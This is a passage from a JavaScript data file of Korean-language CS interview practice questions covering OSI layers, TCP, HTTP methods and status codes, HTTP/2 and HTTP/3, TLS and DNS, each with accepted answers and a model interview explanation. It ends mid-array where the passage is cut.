// 개발자 기술 면접 대비 CS 문제 (네트워크·HTTP / 웹 프론트엔드·보안). 직접 새로 작성한 문제예요.
// 답은 정규화 후 정확히 일치해야 채점되므로 모두 짧은 용어·숫자·출력으로 답하도록 만들었어요.
// JS 실행 결과 문제의 answers[0]은 node로 실제 실행해서 확인한 결과예요 (한 줄, 공백 구분).

const TERM = '다음 설명에 해당하는 용어를 쓰시오.';
const CODE = '다음 상황에 알맞은 HTTP 상태 코드를 숫자로 쓰시오.';
const OUTPUT = '다음 JavaScript 코드의 실행 결과를 공백으로 구분해 한 줄로 쓰시오.';

const network = [
  // ---------------- OSI 7계층 ----------------
  {
    id: 'net-osi-transport', topic: 'Network · OSI 7계층', prompt: 'OSI 7계층 중 다음 설명에 해당하는 계층의 이름을 쓰시오.',
    code: String.raw`- 종단(프로세스) 간 데이터 전달을 책임진다.
- 포트 번호로 어떤 애플리케이션에 전달할지 구분한다.
- 대표 프로토콜: TCP, UDP
- 데이터 단위: 세그먼트(Segment)`,
    answers: ['전송 계층', '전송계층', 'transport layer', 'transport', '4계층', 'L4', '트랜스포트 계층'],
    explain: 'TCP/UDP와 포트 번호는 4계층인 전송 계층의 역할이에요. 3계층(네트워크)은 IP로 호스트까지, 4계층은 포트로 프로세스까지 전달해요.\n면접 답변: 전송 계층은 포트 번호를 이용해 프로세스 간 통신을 담당하는 4계층입니다. 신뢰성 있는 전송이 필요하면 TCP, 빠른 전송이 필요하면 UDP를 사용합니다.\n꼬리 질문: 3계층과 4계층의 주소 체계는 각각 무엇인가요? (IP 주소 / 포트 번호)',
  },
  {
    id: 'net-osi-network', topic: 'Network · OSI 7계층', prompt: 'OSI 7계층 중 다음 설명에 해당하는 계층의 이름을 쓰시오.',
    code: String.raw`- 서로 다른 네트워크 사이에서 목적지까지의 경로를 선택(라우팅)한다.
- 논리 주소인 IP 주소를 사용한다.
- 대표 장비: 라우터
- 데이터 단위: 패킷(Packet)`,
    answers: ['네트워크 계층', '네트워크계층', 'network layer', 'network', '3계층', 'L3'],
    explain: '라우팅과 IP 주소는 3계층인 네트워크 계층의 핵심이에요.\n면접 답변: 네트워크 계층은 IP 주소를 기반으로 패킷이 목적지 호스트까지 갈 경로를 결정하는 3계층입니다. 라우터가 이 계층에서 동작합니다.',
  },
  {
    id: 'net-osi-datalink', topic: 'Network · OSI 7계층', prompt: 'OSI 7계층 중 다음 설명에 해당하는 계층의 이름을 쓰시오.',
    code: String.raw`- 같은 네트워크(링크) 안에서 인접한 노드 간 전송을 담당한다.
- 물리 주소인 MAC 주소를 사용한다.
- 대표 장비: 스위치, 브리지
- 데이터 단위: 프레임(Frame)`,
    answers: ['데이터 링크 계층', '데이터링크 계층', '데이터링크계층', 'data link layer', 'datalink layer', 'data link', '2계층', 'L2'],
    explain: 'MAC 주소, 스위치, 프레임은 2계층인 데이터 링크 계층의 키워드예요.\n면접 답변: 데이터 링크 계층은 MAC 주소로 같은 네트워크 안의 노드끼리 프레임을 주고받는 2계층입니다. 오류 검출(CRC)과 흐름 제어도 이 계층에서 일부 수행합니다.',
  },
  {
    id: 'net-osi-pdu', topic: 'Network · OSI 7계층', prompt: '전송 계층(4계층)에서 TCP가 다루는 데이터 단위(PDU)의 이름을 쓰시오.',
    code: String.raw`애플리케이션 데이터
  → [4계층] TCP 헤더 추가  → ( ? )
  → [3계층] IP 헤더 추가   → 패킷
  → [2계층] 이더넷 헤더 추가 → 프레임
  → [1계층] 비트`,
    answers: ['세그먼트', 'segment', 'segments'],
    explain: '데이터가 아래 계층으로 내려가며 헤더가 붙는 과정을 캡슐화라고 해요. 4계층(TCP)은 세그먼트, 3계층은 패킷, 2계층은 프레임, 1계층은 비트예요. UDP의 단위는 데이터그램이라고 부르기도 해요.\n면접 답변: TCP에서는 세그먼트, IP에서는 패킷, 이더넷에서는 프레임 단위로 데이터를 다룹니다. 각 계층이 헤더를 붙여 내려보내는 것을 캡슐화라고 합니다.',
  },

  // ---------------- TCP / UDP ----------------
  {
    id: 'net-udp', topic: 'Network · TCP vs UDP', prompt: '다음 특징을 가진 전송 계층 프로토콜을 쓰시오.',
    code: String.raw`- 연결 설정 과정 없이 바로 데이터를 보낸다 (비연결형).
- 순서 보장, 재전송, 흐름 제어를 하지 않는다.
- 헤더가 8바이트로 작고 빠르다.
- DNS 조회, 실시간 스트리밍, 온라인 게임에 자주 쓰인다.`,
    answers: ['UDP', 'user datagram protocol'],
    explain: '비연결형, 신뢰성 보장 없음, 작은 헤더는 UDP의 특징이에요. TCP는 연결 지향, 순서 보장, 재전송, 흐름/혼잡 제어를 제공해요.\n면접 답변: TCP는 연결 지향적이며 순서 보장과 재전송으로 신뢰성을 제공하고, UDP는 비연결형으로 신뢰성은 없지만 오버헤드가 적어 빠릅니다. 그래서 파일 전송이나 웹은 TCP, 실시간 스트리밍이나 DNS는 UDP를 주로 사용합니다.\n꼬리 질문: UDP 위에서 신뢰성을 구현한 대표적인 프로토콜은? (QUIC)',
  },
  {
    id: 'net-3way', topic: 'Network · TCP 연결', prompt: TERM,
    code: String.raw`TCP에서 데이터를 보내기 전에 연결을 수립하는 과정이다.
클라이언트 → 서버 : SYN
서버 → 클라이언트 : SYN + ACK
클라이언트 → 서버 : ACK
세 번의 패킷 교환으로 양쪽의 초기 순서 번호(ISN)를 맞춘다.`,
    answers: ['3-way handshake', '3way handshake', 'three-way handshake', 'three way handshake', '3-way 핸드셰이크', '3웨이 핸드셰이크', '쓰리웨이 핸드셰이크', '3-way 핸드쉐이크', '3웨이 핸드쉐이크', '쓰리웨이 핸드쉐이크', '3-way', '3way'],
    explain: 'SYN → SYN+ACK → ACK 세 단계로 연결을 여는 과정이 3-way handshake예요.\n면접 답변: 3-way handshake는 TCP 연결을 수립하는 과정으로, 클라이언트가 SYN을 보내고 서버가 SYN+ACK로 응답한 뒤 클라이언트가 ACK를 보내 연결이 성립됩니다. 이 과정에서 양쪽이 서로의 초기 시퀀스 번호를 확인하고 송수신 준비가 되었음을 보장합니다.\n꼬리 질문: 왜 2-way가 아니라 3-way인가요? (서버도 자신의 SYN에 대한 ACK를 받아야 양방향 연결을 확인할 수 있기 때문)',
  },
  {
    id: 'net-3way-second', topic: 'Network · TCP 연결', prompt: '3-way handshake에서 빈칸 (가)에 들어갈 패킷(플래그)을 쓰시오.',
    code: String.raw`[Client]                    [Server]
   |  ------- SYN ------->     |   (LISTEN)
   |  <------ (가) -------     |   (SYN_RCVD)
   |  ------- ACK ------->     |   (ESTABLISHED)`,
    answers: ['SYN+ACK', 'SYN-ACK', 'SYN/ACK', 'SYNACK', 'SYN ACK', 'SYN, ACK'],
    explain: '서버는 클라이언트의 SYN에 대한 확인(ACK)과 자신의 연결 요청(SYN)을 한 패킷에 담아 보내요.\n면접 답변: 두 번째 단계에서 서버는 SYN과 ACK 플래그를 모두 세운 패킷을 보냅니다. 클라이언트의 요청을 확인함과 동시에 서버 쪽 연결도 요청하는 것입니다.',
  },
  {
    id: 'net-4way', topic: 'Network · TCP 연결', prompt: TERM,
    code: String.raw`TCP 연결을 종료하는 과정이다.
1) 클라이언트 → 서버 : FIN
2) 서버 → 클라이언트 : ACK   (서버는 남은 데이터를 마저 보낼 수 있음)
3) 서버 → 클라이언트 : FIN
4) 클라이언트 → 서버 : ACK`,
    answers: ['4-way handshake', '4way handshake', 'four-way handshake', 'four way handshake', '4-way 핸드셰이크', '4웨이 핸드셰이크', '포웨이 핸드셰이크', '4-way 핸드쉐이크', '4웨이 핸드쉐이크', '포웨이 핸드쉐이크', '4-way', '4way'],
    explain: 'FIN/ACK를 양방향으로 한 번씩 주고받아 총 4번 교환하므로 4-way handshake예요. 서버가 ACK와 FIN을 따로 보내는 이유는 아직 보낼 데이터가 남아 있을 수 있기 때문이에요.\n면접 답변: 4-way handshake는 TCP 연결 종료 과정으로, 한쪽이 FIN을 보내면 상대는 ACK로 응답하고, 남은 데이터를 다 보낸 뒤 자신도 FIN을 보내 ACK를 받습니다. 연결 수립과 달리 ACK와 FIN을 분리하는 이유는 반대 방향 데이터 전송이 아직 남아 있을 수 있기 때문입니다.',
  },
  {
    id: 'net-time-wait', topic: 'Network · TCP 연결', prompt: '연결 종료 시 먼저 FIN을 보낸 쪽이 마지막 ACK를 보낸 뒤 일정 시간 머무르는 TCP 상태의 이름을 쓰시오.',
    code: String.raw`먼저 종료를 요청한 쪽(Active Close)은 마지막 ACK를 보낸 뒤
바로 CLOSED가 되지 않고 2MSL 동안 이 상태로 대기한다.
- 마지막 ACK가 유실되어 상대가 FIN을 재전송하면 다시 ACK를 보내기 위해
- 지연된 이전 연결의 패킷이 새 연결에 섞이지 않게 하기 위해
서버가 짧은 연결을 대량으로 먼저 끊으면 이 상태의 소켓이 쌓여 포트가 고갈될 수 있다.`,
    answers: ['TIME_WAIT', 'TIME-WAIT', 'TIMEWAIT', 'TIME WAIT', '타임웨이트', '타임 웨이트'],
    explain: 'Active Close 쪽은 FIN_WAIT_1 → FIN_WAIT_2 → TIME_WAIT → CLOSED 순으로 상태가 바뀌어요. TIME_WAIT는 2MSL 동안 유지돼요.\n면접 답변: TIME_WAIT는 먼저 연결을 끊은 쪽이 마지막 ACK를 보낸 뒤 2MSL 동안 대기하는 상태입니다. ACK 유실 시 재전송된 FIN에 응답하고, 늦게 도착한 이전 연결의 패킷이 새 연결에 섞이는 것을 막기 위해 존재합니다.\n꼬리 질문: TIME_WAIT가 많이 쌓일 때 해결 방법은? (keep-alive로 연결 재사용, 커넥션 풀, SO_REUSEADDR 등)',
  },
  {
    id: 'net-flow-control', topic: 'Network · TCP 제어', prompt: TERM,
    code: String.raw`송신 측이 수신 측의 처리 속도보다 빠르게 데이터를 보내
수신 버퍼가 넘치는 것을 막기 위한 TCP의 기능이다.
수신 측이 알려 주는 윈도우 크기(rwnd)만큼만 응답 없이 보낼 수 있으며,
대표적으로 슬라이딩 윈도우 방식을 사용한다.`,
    answers: ['흐름 제어', '흐름제어', 'flow control'],
    explain: '송신자 ↔ 수신자 사이의 속도 차이를 조절하는 것은 흐름 제어, 네트워크 전체의 혼잡을 조절하는 것은 혼잡 제어예요.\n면접 답변: 흐름 제어는 수신 측의 버퍼가 넘치지 않도록 송신 속도를 조절하는 기능으로, 수신 측이 알려 주는 윈도우 크기만큼만 보내는 슬라이딩 윈도우 방식을 사용합니다. 혼잡 제어가 네트워크 상태를 보는 것과 달리 흐름 제어는 수신자의 처리 능력을 기준으로 합니다.',
  },
  {
    id: 'net-congestion-control', topic: 'Network · TCP 제어', prompt: TERM,
    code: String.raw`네트워크 내부(라우터 등)에 트래픽이 몰려 패킷 손실이 생기는 것을 막기 위해
송신 측이 전송량을 스스로 조절하는 TCP의 기능이다.
- Slow Start: 윈도우를 1부터 지수적으로 증가
- AIMD: 선형 증가, 손실 시 절반으로 감소
- Fast Retransmit / Fast Recovery`,
    answers: ['혼잡 제어', '혼잡제어', 'congestion control'],
    explain: 'Slow Start, AIMD, 혼잡 윈도우(cwnd)는 혼잡 제어의 키워드예요.\n면접 답변: 혼잡 제어는 네트워크의 혼잡 상황을 감지해 송신량을 줄이는 기능으로, Slow Start로 빠르게 늘리다가 임계점 이후 AIMD로 선형 증가시키고 손실이 감지되면 윈도우를 줄입니다. 흐름 제어가 수신자를 보호한다면 혼잡 제어는 네트워크 전체를 보호합니다.',
  },

  // ---------------- HTTP 메서드 ----------------
  {
    id: 'net-idempotent', topic: 'HTTP · 메서드', prompt: TERM,
    code: String.raw`같은 요청을 한 번 보내든 여러 번 보내든
서버의 상태(결과)가 동일하게 유지되는 성질이다.
예) DELETE /users/7 을 3번 보내도 7번 유저가 삭제된 상태는 같다.
이 성질이 있으면 네트워크 오류 시 클라이언트가 안전하게 재시도할 수 있다.`,
    answers: ['멱등성', '멱등', 'idempotent', 'idempotency', 'idempotence'],
    explain: 'GET, PUT, DELETE, HEAD, OPTIONS는 멱등, POST는 멱등이 아니에요. 응답 코드가 달라지는 것(200 → 404)은 상관없고 서버 상태가 같은지가 기준이에요.\n면접 답변: 멱등성은 같은 요청을 여러 번 보내도 서버 상태가 한 번 보낸 것과 같은 성질입니다. GET, PUT, DELETE는 멱등하고 POST는 멱등하지 않아서, 재시도 정책을 설계할 때 중요한 기준이 됩니다.\n꼬리 질문: 안전한(safe) 메서드와 멱등 메서드의 차이는? (safe는 서버 상태를 아예 바꾸지 않는 것: GET, HEAD)',
  },
  {
    id: 'net-not-idempotent', topic: 'HTTP · 메서드', prompt: '다음 HTTP 메서드 중 멱등(idempotent)하지 않은 것을 하나 쓰시오.',
    code: String.raw`GET    /orders/1
PUT    /orders/1   { "status": "PAID" }
DELETE /orders/1
POST   /orders     { "item": "book" }
HEAD   /orders/1`,
    answers: ['POST'],
    explain: 'POST /orders를 여러 번 보내면 주문이 여러 개 생기므로 서버 상태가 매번 달라져요. PUT은 같은 값으로 덮어쓰므로 멱등이에요.\n면접 답변: 보기 중 POST만 멱등하지 않습니다. POST는 호출할 때마다 새 리소스를 생성할 수 있어서, 결제 같은 API에서는 Idempotency-Key 같은 별도 장치로 중복 처리를 막습니다.',
  },
  {
    id: 'net-patch', topic: 'HTTP · 메서드', prompt: '다음 상황에 가장 알맞은 HTTP 메서드를 쓰시오.',
    code: String.raw`회원 정보 { name, email, phone, address } 중
phone 필드 하나만 수정하고 싶다.
리소스 전체를 교체하지 않고 "일부분만" 변경하는 요청을 보내려 한다.

??? /users/42
{ "phone": "010-1234-5678" }`,
    answers: ['PATCH'],
    explain: 'PUT은 리소스 전체를 교체(빠진 필드는 비워질 수 있음), PATCH는 일부만 수정해요.\n면접 답변: 일부 필드만 수정할 때는 PATCH를 사용합니다. PUT은 리소스 전체를 대체하는 의미라 보내지 않은 필드가 사라질 수 있고, PATCH는 전달한 필드만 부분 수정합니다.',
  },

  // ---------------- 상태 코드 ----------------
  {
    id: 'net-301', topic: 'HTTP · 상태 코드', prompt: CODE,
    code: String.raw`사이트 도메인을 old-shop.com 에서 new-shop.com 으로 완전히 옮겼다.
앞으로 old-shop.com 의 모든 주소는 영구적으로 새 주소를 사용해야 하며,
검색 엔진도 새 URL을 색인하도록 알리고 싶다. (Moved Permanently)`,
    answers: ['301'],
    explain: '영구 이동은 301, 임시 이동은 302예요. 301은 브라우저/검색엔진이 새 주소를 기억(캐시)해요.\n면접 답변: 영구적으로 주소가 바뀐 경우 301 Moved Permanently를 사용합니다. 검색 엔진이 새 URL로 색인을 옮기고 브라우저도 리다이렉트를 캐시합니다.',
  },
  {
    id: 'net-302', topic: 'HTTP · 상태 코드', prompt: CODE,
    code: String.raw`로그인하지 않은 사용자가 /mypage 에 접근하면
잠깐 /login 페이지로 보낸다. /mypage 주소 자체는 바뀐 것이 아니며
다음에도 원래 주소로 요청해야 한다.
응답의 Reason Phrase는 "Found" 이다.`,
    answers: ['302'],
    explain: '302 Found는 임시 리다이렉트예요. 메서드를 유지해야 하면 307, 영구 이동이면서 메서드를 유지하면 308을 써요.\n면접 답변: 302는 리소스가 일시적으로 다른 위치에 있음을 알리는 임시 리다이렉트로, 원래 URL은 유지됩니다. 301과 달리 검색 엔진이 원래 URL을 계속 사용합니다.\n꼬리 질문: 302와 307의 차이는? (307은 요청 메서드와 본문 변경을 허용하지 않음)',
  },
  {
    id: 'net-304', topic: 'HTTP · 상태 코드', prompt: CODE,
    code: String.raw`GET /logo.png
If-None-Match: "abc123"

서버의 logo.png ETag도 여전히 "abc123"이라 바뀐 것이 없다.
본문(body) 없이 "브라우저 캐시를 그대로 써라"라고 응답하려 한다.`,
    answers: ['304'],
    explain: '조건부 요청(If-None-Match / If-Modified-Since)의 결과 리소스가 변하지 않았으면 304 Not Modified를 본문 없이 보내요.\n면접 답변: 304 Not Modified는 클라이언트 캐시가 아직 유효하다는 뜻으로, 본문 없이 응답해 대역폭을 절약합니다. ETag나 Last-Modified를 이용한 조건부 요청에서 사용됩니다.',
  },
  {
    id: 'net-401', topic: 'HTTP · 상태 코드', prompt: CODE,
    code: String.raw`GET /api/me
(Authorization 헤더 없음 또는 만료된 토큰)

서버는 "당신이 누구인지 알 수 없다, 먼저 인증(로그인)하라"고 응답한다.`,
    answers: ['401'],
    explain: '401 Unauthorized는 이름과 달리 "인증(Authentication) 실패"를 뜻해요. 누구인지는 알지만 권한이 없으면 403이에요.\n면접 답변: 401은 인증 정보가 없거나 유효하지 않을 때 사용하고, 403은 인증은 되었지만 해당 리소스에 대한 권한이 없을 때 사용합니다. 즉 401은 "누구세요?", 403은 "당신은 안 됩니다"입니다.',
  },
  {
    id: 'net-403', topic: 'HTTP · 상태 코드', prompt: CODE,
    code: String.raw`일반 회원으로 정상 로그인한 사용자가
DELETE /admin/users/3 (관리자 전용 API)를 호출했다.
서버는 사용자가 누구인지 알고 있지만 이 작업을 할 권한이 없다.`,
    answers: ['403'],
    explain: '인증은 성공했지만 인가(Authorization)에 실패한 경우는 403 Forbidden이에요.\n면접 답변: 403 Forbidden은 인증된 사용자이지만 해당 리소스에 접근할 권한이 없을 때 반환합니다. 401과의 차이는 인증 여부이며, 403은 다시 로그인해도 결과가 같습니다.',
  },
  {
    id: 'net-404', topic: 'HTTP · 상태 코드', prompt: CODE,
    code: String.raw`GET /api/products/999999

요청 형식은 올바르지만 999999번 상품이 서버에 존재하지 않는다.`,
    answers: ['404'],
    explain: '요청한 리소스를 찾을 수 없으면 404 Not Found예요. 요청 형식 자체가 잘못되었다면 400이에요.\n면접 답변: 404는 요청한 리소스가 서버에 존재하지 않을 때 반환합니다. 참고로 권한 없는 리소스의 존재 자체를 숨기고 싶을 때 403 대신 404를 쓰기도 합니다.',
  },
  {
    id: 'net-409', topic: 'HTTP · 상태 코드', prompt: CODE,
    code: String.raw`POST /api/users
{ "email": "kim@example.com", ... }

이미 같은 이메일로 가입된 회원이 있어서,
현재 서버 리소스 상태와 "충돌"하여 요청을 처리할 수 없다. (Conflict)`,
    answers: ['409'],
    explain: '리소스의 현재 상태와 충돌하는 요청(중복 생성, 버전 충돌 등)에는 409 Conflict를 써요.\n면접 답변: 409 Conflict는 요청이 서버의 현재 상태와 충돌할 때 사용합니다. 중복 이메일 가입이나 낙관적 락 버전 충돌 같은 경우가 대표적입니다.',
  },
  {
    id: 'net-429', topic: 'HTTP · 상태 코드', prompt: CODE,
    code: String.raw`공개 API에 "IP당 1분에 100회" 호출 제한(Rate Limit)을 걸었다.
어떤 클라이언트가 1분 안에 101번째 요청을 보냈다.
응답에 Retry-After: 30 헤더를 함께 넣으려 한다.`,
    answers: ['429'],
    explain: '요청 횟수 제한을 초과하면 429 Too Many Requests를 반환하고, Retry-After로 언제 다시 시도할지 알려 줄 수 있어요.\n면접 답변: 429 Too Many Requests는 클라이언트가 정해진 시간 안에 너무 많은 요청을 보냈을 때 사용합니다. 토큰 버킷 같은 알고리즘으로 Rate Limiting을 구현하고, Retry-After 헤더로 재시도 시점을 안내합니다.',
  },
  {
    id: 'net-500', topic: 'HTTP · 상태 코드', prompt: CODE,
    code: String.raw`스프링 컨트롤러에서 처리되지 않은 NullPointerException이 터졌다.
클라이언트 요청에는 문제가 없었고, 서버 코드 내부 오류다.
가장 일반적인 서버 오류 코드로 응답한다.`,
    answers: ['500'],
    explain: '서버 내부에서 예상치 못한 오류가 나면 500 Internal Server Error예요. 4xx는 클라이언트 잘못, 5xx는 서버 잘못이에요.\n면접 답변: 500은 서버 내부에서 예기치 못한 예외가 발생했을 때의 일반적인 오류 코드입니다. 실무에서는 전역 예외 처리기로 예외를 잡아 적절한 4xx/5xx와 에러 메시지로 변환합니다.',
  },
  {
    id: 'net-502', topic: 'HTTP · 상태 코드', prompt: CODE,
    code: String.raw`[브라우저] → [Nginx (리버스 프록시)] → [Spring Boot :8080]

Spring Boot 프로세스가 죽어 있어서
Nginx가 뒤쪽(upstream) 서버로부터 올바른 응답을 받지 못했다.
Nginx가 브라우저에게 돌려주는 코드는? (Bad Gateway)`,
    answers: ['502'],
    explain: '게이트웨이/프록시가 upstream 서버에서 잘못된 응답을 받거나 연결에 실패하면 502 Bad Gateway, upstream 응답이 너무 늦으면 504 Gateway Timeout이에요.\n면접 답변: 502 Bad Gateway는 프록시나 게이트웨이 역할의 서버가 뒤쪽 서버로부터 유효한 응답을 받지 못했을 때 발생합니다. 보통 WAS가 죽었거나 포트 설정이 잘못된 경우라 upstream 서버 상태부터 확인합니다.',
  },
  {
    id: 'net-503', topic: 'HTTP · 상태 코드', prompt: CODE,
    code: String.raw`서버 점검 시간(02:00~04:00) 동안 모든 요청에
"지금은 일시적으로 서비스를 제공할 수 없다"고 응답하려 한다.
과부하로 잠시 요청을 받을 수 없을 때도 같은 코드를 쓴다. (Service Unavailable)`,
    answers: ['503'],
    explain: '일시적인 서비스 불가(점검, 과부하)는 503 Service Unavailable이며 Retry-After를 함께 보낼 수 있어요.\n면접 답변: 503은 서버가 점검 중이거나 과부하로 일시적으로 요청을 처리할 수 없을 때 사용합니다. 일시적인 상태라는 점에서 500과 구분됩니다.',
  },

  // ---------------- HTTP 버전 ----------------
  {
    id: 'net-keep-alive', topic: 'HTTP · 버전', prompt: TERM,
    code: String.raw`HTTP/1.0에서는 요청 하나마다 TCP 연결을 새로 맺고 끊었다.
HTTP/1.1부터는 기본적으로 한 번 맺은 TCP 연결을 끊지 않고
여러 요청/응답에 재사용한다. 이 연결 방식을 무엇이라 하는가?
(헤더 이름이기도 하다: Connection: ?????)`,
    answers: ['keep-alive', 'keepalive', 'keep alive', '킵얼라이브', '킵 얼라이브', 'persistent connection', '지속 연결', '영속 연결', '지속적 연결'],
    explain: '지속 연결(Persistent Connection)은 3-way handshake 비용을 줄여 줘요. HTTP/1.1에서는 기본값이에요.\n면접 답변: Keep-Alive는 하나의 TCP 연결을 여러 HTTP 요청에 재사용하는 방식으로, 매 요청마다 handshake하는 비용을 줄입니다. HTTP/1.1부터 기본으로 적용됩니다.',
  },
  {
    id: 'net-hol-blocking', topic: 'HTTP · 버전', prompt: TERM,
    code: String.raw`HTTP/1.1의 한 연결에서는 응답을 요청 순서대로 돌려줘야 해서,
앞선 요청의 응답이 느리면 뒤의 요청들이 모두 기다려야 한다.
이렇게 맨 앞의 처리가 막혀 뒤가 줄줄이 지연되는 문제를 무엇이라 하는가?`,
    answers: ['HOL blocking', 'HOL', 'Head-of-Line Blocking', 'Head of Line Blocking', 'HOLB', 'HOL 블로킹', '헤드 오브 라인 블로킹', 'Head-of-Line'],
    explain: 'HTTP/2는 멀티플렉싱으로 HTTP 레벨의 HOL을 해결했지만, TCP 레벨의 HOL(패킷 하나 유실 시 전체 대기)은 남아 HTTP/3(QUIC)에서 해결돼요.\n면접 답변: HOL Blocking은 앞선 요청이 지연되면 뒤 요청까지 막히는 문제입니다. HTTP/2는 멀티플렉싱으로 애플리케이션 계층의 HOL을 해결했고, TCP 계층의 HOL은 UDP 기반 QUIC을 쓰는 HTTP/3에서 해결했습니다.',
  },
  {
    id: 'net-http2-multiplexing', topic: 'HTTP · 버전', prompt: '다음 설명에 해당하는 HTTP/2의 핵심 기능을 쓰시오.',
    code: String.raw`- 하나의 TCP 연결 안에서 여러 개의 스트림을 동시에 주고받는다.
- 각 요청/응답을 작은 프레임으로 쪼개고, 스트림 ID로 구분해 섞어 보낸 뒤 다시 조립한다.
- 그래서 도메인 샤딩이나 이미지 스프라이트 같은 HTTP/1.1 시절 꼼수가 덜 필요해졌다.`,
    answers: ['멀티플렉싱', 'multiplexing', '다중화', '스트림 멀티플렉싱'],
    explain: 'HTTP/2의 주요 특징: 바이너리 프레이밍, 멀티플렉싱, 헤더 압축(HPACK), 서버 푸시. 이 중 하나의 연결로 병렬 전송하는 것이 멀티플렉싱이에요.\n면접 답변: HTTP/2는 하나의 연결에서 여러 요청과 응답을 프레임 단위로 쪼개 동시에 주고받는 멀티플렉싱을 지원합니다. 이로써 HTTP/1.1의 HOL Blocking과 다중 연결 문제를 줄였고, HPACK으로 헤더도 압축합니다.',
  },
  {
    id: 'net-quic', topic: 'HTTP · 버전', prompt: 'HTTP/3가 전송 계층으로 사용하는, UDP 기반 프로토콜의 이름을 쓰시오.',
    code: String.raw`HTTP/1.1, HTTP/2 : HTTP  →  TLS  →  TCP
HTTP/3           : HTTP  →  ( ? )  →  UDP

- TLS 1.3이 내장되어 연결 수립이 1-RTT(재연결 시 0-RTT)로 빠르다.
- 스트림마다 독립적으로 손실을 복구해 TCP의 HOL Blocking이 없다.
- 연결 ID를 써서 와이파이 ↔ LTE 전환 시에도 연결이 유지된다.`,
    answers: ['QUIC'],
    explain: 'QUIC은 구글이 만든 UDP 기반 전송 프로토콜로, HTTP/3의 기반이에요.\n면접 답변: HTTP/3는 TCP 대신 UDP 위의 QUIC을 사용합니다. QUIC은 TLS를 내장해 handshake를 줄이고, 스트림별 독립 전송으로 TCP의 HOL Blocking 문제를 해결합니다.',
  },

  // ---------------- HTTPS / 암호화 ----------------
  {
    id: 'net-tls', topic: 'Network · HTTPS', prompt: 'HTTPS에서 HTTP 아래에 놓여 암호화·인증·무결성을 제공하는 보안 프로토콜의 이름을 쓰시오.',
    code: String.raw`HTTPS = HTTP over ( ? )

ClientHello → ServerHello + 인증서 → 키 교환 → Finished
handshake로 세션 키를 합의한 뒤 그 키로 HTTP 데이터를 암호화해 주고받는다.
(예전 이름은 SSL이다)`,
    answers: ['TLS', 'Transport Layer Security', 'SSL/TLS', 'TLS/SSL', 'SSL'],
    explain: 'SSL은 TLS의 옛 버전 이름으로, 현재는 TLS 1.2/1.3이 쓰여요.\n면접 답변: HTTPS는 HTTP를 TLS 위에서 동작시켜 통신을 암호화합니다. TLS handshake에서 서버 인증서로 서버를 검증하고 키를 교환한 뒤, 합의된 대칭키로 실제 데이터를 암호화합니다.',
  },
  {
    id: 'net-symmetric-key', topic: 'Network · 암호화', prompt: 'TLS handshake가 끝난 뒤 실제 HTTP 데이터를 암호화할 때 쓰는 방식은 대칭키와 비대칭키 중 무엇인지 쓰시오.',
    code: String.raw`- 비대칭키(공개키) 암호화: 안전하지만 연산이 매우 느리다.
- 대칭키 암호화: 빠르지만 키를 안전하게 나눠 갖는 것이 어렵다.

TLS는 두 방식의 장점을 섞어 쓴다.
handshake 과정에서 키를 안전하게 교환한 뒤,
본 데이터 통신에는 ( ? ) 암호화를 사용한다.`,
    answers: ['대칭키', '대칭키 암호화', '대칭 키', '대칭', 'symmetric', 'symmetric key', '세션키', '세션 키', 'session key'],
    explain: '비대칭키(또는 ECDHE 키 교환)로 세션 키를 안전하게 공유하고, 이후 데이터는 빠른 대칭키(AES 등)로 암호화해요.\n면접 답변: HTTPS는 handshake 단계에서 공개키 방식이나 Diffie-Hellman으로 세션 키를 안전하게 교환하고, 실제 데이터는 그 세션 키로 대칭키 암호화합니다. 비대칭키는 느리기 때문에 키 교환에만 쓰고 대량 데이터는 빠른 대칭키로 처리하는 하이브리드 방식입니다.',
  },
  {
    id: 'net-asymmetric-key', topic: 'Network · 암호화', prompt: TERM,
    code: String.raw`암호화 키와 복호화 키가 서로 다른 암호화 방식이다.
누구에게나 공개하는 키와 본인만 가진 키 한 쌍을 사용한다.
- 공개키로 암호화 → 개인키로만 복호화 (기밀성)
- 개인키로 서명 → 공개키로 검증 (전자서명)
대표 알고리즘: RSA, ECC`,
    answers: ['비대칭키 암호화', '비대칭키', '비대칭 키', '비대칭 암호화', '비대칭', '공개키 암호화', '공개키 암호', '공개키', 'asymmetric', 'asymmetric key', 'asymmetric encryption', 'public key', 'public key cryptography', '공개키 암호화 방식', '비대칭키 암호화 방식'],
    explain: '키 한 쌍(공개키/개인키)을 쓰는 방식이 비대칭키(공개키) 암호화예요. 대칭키는 같은 키로 암·복호화해요(AES).\n면접 답변: 비대칭키 암호화는 공개키와 개인키 한 쌍을 사용해, 공개키로 암호화한 데이터는 개인키로만 복호화할 수 있습니다. 키 배송 문제가 없지만 느리기 때문에 주로 키 교환과 전자서명에 사용합니다.',
  },
  {
    id: 'net-ca', topic: 'Network · HTTPS', prompt: '서버 인증서에 전자서명을 해서 "이 공개키가 진짜 그 도메인의 것"임을 보증해 주는 신뢰 기관을 무엇이라 하는지 쓰시오.',
    code: String.raw`브라우저는 서버가 보낸 인증서를 받으면
인증서에 서명한 ( ? )의 공개키(브라우저/OS에 미리 내장)로 서명을 검증한다.
검증에 실패하면 "연결이 비공개로 설정되어 있지 않습니다" 경고가 뜬다.
예) Let's Encrypt, DigiCert`,
    answers: ['CA', '인증 기관', '인증기관', 'Certificate Authority', '인증서 발급 기관', '인증 기관(CA)', '루트 CA'],
    explain: 'CA(Certificate Authority)가 서버 공개키와 도메인 정보에 서명한 것이 인증서예요. 이로써 중간자 공격(MITM)을 막아요.\n면접 답변: CA는 인증서를 발급하고 서명해 서버 공개키의 진위를 보증하는 기관입니다. 브라우저는 내장된 루트 CA 공개키로 인증서 체인을 검증해 접속한 서버가 진짜인지 확인합니다.',
  },

  // ---------------- DNS / URL ----------------
  {
    id: 'net-dns', topic: 'Network · DNS', prompt: TERM,
    code: String.raw`사람이 읽기 쉬운 도메인 이름(www.example.com)을
컴퓨터가 통신에 쓰는 IP 주소(93.184.216.34)로 바꿔 주는 시스템이다.
브라우저 캐시 → OS 캐시(hosts) → 리졸버 → 루트 → TLD(.com) → 권한 있는 네임서버
순으로 조회하며, 결과는 TTL 동안 캐시된다.`,
    answers: ['DNS', 'Domain Name System', '도메인 네임 시스템'],
    explain: 'DNS는 도메인 → IP 변환을 위한 분산 계층형 시스템이에요. 기본적으로 UDP 53번 포트를 사용해요.\n면접 답변: DNS는 도메인 이름을 IP 주소로 변환하는 시스템입니다. 로컬 캐시에 없으면 리졸버가 루트, TLD, 권한 있는 네임서버 순으로 재귀적·반복적으로 질의해 IP를 얻고, TTL 동안 캐시합니다.',
  },
  {
